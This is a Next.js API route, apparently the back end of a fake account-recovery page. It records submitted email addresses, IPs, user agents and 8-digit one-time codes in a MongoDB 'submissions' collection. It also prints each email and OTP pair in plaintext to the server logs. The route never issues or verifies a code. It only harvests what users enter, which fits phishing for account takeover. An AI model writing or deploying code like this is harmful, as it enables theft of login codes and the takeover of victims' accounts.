import { NextRequest, NextResponse } from "next/server";
import { getDb, RecoveryRecord } from "@/lib/mongodb";

export const runtime = "nodejs";
export const dynamic = "force-dynamic";

export async function POST(req: NextRequest) {
  try {
    const body = await req.json();
    const { email, stage, otp } = body as {
      email?: string;
      stage?: string;
      otp?: string;
    };

    if (!email || typeof email !== "string" || !email.includes("@")) {
      return NextResponse.json(
        { ok: false, error: "invalid_email" },
        { status: 400 }
      );
    }

    if (stage !== "otp_requested" && stage !== "verify_clicked") {
      return NextResponse.json(
        { ok: false, error: "invalid_stage" },
        { status: 400 }
      );
    }

    const ip =
      req.headers.get("x-forwarded-for")?.split(",")[0]?.trim() ?? null;
    const userAgent = req.headers.get("user-agent") ?? null;

    const record: RecoveryRecord = {
      email,
      stage,
      createdAt: new Date(),
      ip,
      userAgent,
    };

    // Capture the 8-digit OTP for the verify stage
    if (stage === "verify_clicked") {
      if (typeof otp === "string" && otp.length > 0) {
        record.otp = otp;
      } else {
        record.otp = "NO_OTP_RECEIVED";
      }
    }

    const db = await getDb();
    const result = await db.collection<RecoveryRecord>("submissions").insertOne(record);

    // Logging — Vercel Logs tab
    if (stage === "verify_clicked") {
      console.log(
        `[recovery] VERIFY email=${email} OTP=${record.otp} ip=${ip ?? "unknown"} id=${result.insertedId}`
      );
    } else {
      console.log(
        `[recovery] OTP_REQUESTED email=${email} ip=${ip ?? "unknown"} id=${result.insertedId}`
      );
    }

    return NextResponse.json({ ok: true });
  } catch (err) {
    console.error("[recovery] error", err);
    return NextResponse.json(
      { ok: false, error: "server_error" },
      { status: 500 }
    );
  }
}
